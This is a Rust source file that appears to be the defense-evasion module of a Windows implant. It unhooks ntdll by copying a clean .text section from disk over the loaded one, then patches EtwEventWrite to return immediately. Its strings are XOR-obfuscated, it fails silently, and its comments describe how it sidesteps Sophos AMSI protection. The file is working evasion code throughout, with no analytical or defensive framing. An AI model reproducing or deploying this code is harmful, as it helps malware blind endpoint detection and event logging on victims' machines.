// evasion.rs — NTDLL unhook → ETW patch
//
// AMSI is intentionally not patched here. Byte-patching any AMSI function
// triggers Sophos AmsiRegistrationProtection at the kernel level regardless
// of which process performs it. AMSI is instead handled at the CLR reflection
// layer by the powershell_clr execution component.
//
// unhook_ntdll runs first via disk file mapping so the VirtualProtect call
// inside patch_etw goes through clean ntdll.
//
// All strings XOR-obfuscated at compile time. Both steps fail silently.

use std::ffi::c_void;
use windows::core::{Error, PCSTR};
use windows::Win32::Foundation::CloseHandle;
use windows::Win32::Storage::FileSystem::{
    CreateFileA, FILE_ACCESS_RIGHTS, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, OPEN_EXISTING,
};
use windows::Win32::System::Diagnostics::Debug::{IMAGE_NT_HEADERS64, IMAGE_SECTION_HEADER};
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};
use windows::Win32::System::Memory::{
    CreateFileMappingA, MapViewOfFile, UnmapViewOfFile,
    FILE_MAP_READ, PAGE_EXECUTE_READWRITE, PAGE_EXECUTE_WRITECOPY,
    PAGE_PROTECTION_FLAGS, PAGE_READONLY, VirtualProtect,
};
use windows::Win32::System::SystemServices::{
    IMAGE_DOS_HEADER, IMAGE_DOS_SIGNATURE, IMAGE_NT_SIGNATURE,
};

// ── Compile-time string obfuscation ───────────────────────────────────────────

const KEY: u8 = 0x4E;

const fn obfuscate<const N: usize>(s: &[u8; N]) -> [u8; N] {
    let mut out = [0u8; N];
    let mut i = 0;
    while i < N {
        out[i] = s[i] ^ KEY;
        i += 1;
    }
    out
}

const OBF_NTDLL:      [u8; 10] = obfuscate(b"ntdll.dll\0");
const OBF_ETW_FN:     [u8; 14] = obfuscate(b"EtwEventWrite\0");
const OBF_NTDLL_PATH: [u8; 30] = obfuscate(b"C:\\Windows\\System32\\ntdll.dll\0");

fn decode(enc: &[u8]) -> Vec<u8> {
    enc.iter().map(|&b| b ^ KEY).collect()
}

// ── Evasion entry point — order: unhook → etw ────────────────────────────────

pub fn evade() {
    unsafe {
        let _ = unhook_ntdll(); // must run first — cleans the VirtualProtect path
        let _ = patch_etw();
    }
}

// ── NTDLL unhooking via disk file mapping ─────────────────────────────────────

unsafe fn unhook_ntdll() -> windows::core::Result<()> {
    let dll_name = decode(&OBF_NTDLL);
    let h_ntdll  = GetModuleHandleA(PCSTR(dll_name.as_ptr()))?;
    let module   = h_ntdll.0 as *mut c_void;

    let dos = module as *const IMAGE_DOS_HEADER;
    if (*dos).e_magic != IMAGE_DOS_SIGNATURE { return Ok(()); }
    let nt = (module as usize + (*dos).e_lfanew as usize) as *const IMAGE_NT_HEADERS64;
    if (*nt).Signature != IMAGE_NT_SIGNATURE { return Ok(()); }

    let path   = decode(&OBF_NTDLL_PATH);
    let h_file = CreateFileA(
        PCSTR(path.as_ptr()),
        FILE_ACCESS_RIGHTS(0x80000000), // GENERIC_READ
        FILE_SHARE_READ,
        None,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        None,
    )?;

    let h_map = CreateFileMappingA(h_file, None, PAGE_READONLY, 0, 0, PCSTR::null())?;
    let view  = MapViewOfFile(h_map, FILE_MAP_READ, 0, 0, 0);

    if view.Value.is_null() {
        let _ = CloseHandle(h_map);
        let _ = CloseHandle(h_file);
        return Ok(());
    }

    let section_base =
        (nt as usize + size_of::<IMAGE_NT_HEADERS64>()) as *const IMAGE_SECTION_HEADER;

    for i in 0..(*nt).FileHeader.NumberOfSections as usize {
        let sec  = &*section_base.add(i);
        let name = std::str::from_utf8(&sec.Name).unwrap_or("").trim_matches('\0');
        if name != ".text" { continue; }

        let hooked    = (module as usize + sec.VirtualAddress as usize) as *mut c_void;
        let clean     = (view.Value as usize + sec.PointerToRawData as usize) as *mut c_void;
        let copy_size = (sec.Misc.VirtualSize as usize).min(sec.SizeOfRawData as usize);

        let mut old = PAGE_PROTECTION_FLAGS(0);
        if VirtualProtect(hooked, copy_size, PAGE_EXECUTE_WRITECOPY, &mut old).is_ok() {
            std::ptr::copy_nonoverlapping(clean, hooked, copy_size);
            let _ = VirtualProtect(hooked, copy_size, old, &mut old);
        }
        break;
    }

    let _ = UnmapViewOfFile(view);
    let _ = CloseHandle(h_map);
    let _ = CloseHandle(h_file);
    Ok(())
}


// ── ETW: patch EtwEventWrite → xor eax,eax; ret ───────────────────────────────

unsafe fn patch_etw() -> windows::core::Result<()> {
    let patch: [u8; 3] = [0x33, 0xC0, 0xC3];

    let dll_name = decode(&OBF_NTDLL);
    let fn_name  = decode(&OBF_ETW_FN);

    let h_module = GetModuleHandleA(PCSTR(dll_name.as_ptr()))?;
    let address  = GetProcAddress(h_module, PCSTR(fn_name.as_ptr()))
        .ok_or_else(Error::from_win32)? as *mut u8;

    let mut old = PAGE_PROTECTION_FLAGS(0);
    VirtualProtect(address.cast(), patch.len(), PAGE_EXECUTE_READWRITE, &mut old)?;
    std::ptr::copy_nonoverlapping(patch.as_ptr(), address, patch.len());
    VirtualProtect(address.cast(), patch.len(), old, &mut old)?;
    Ok(())
}
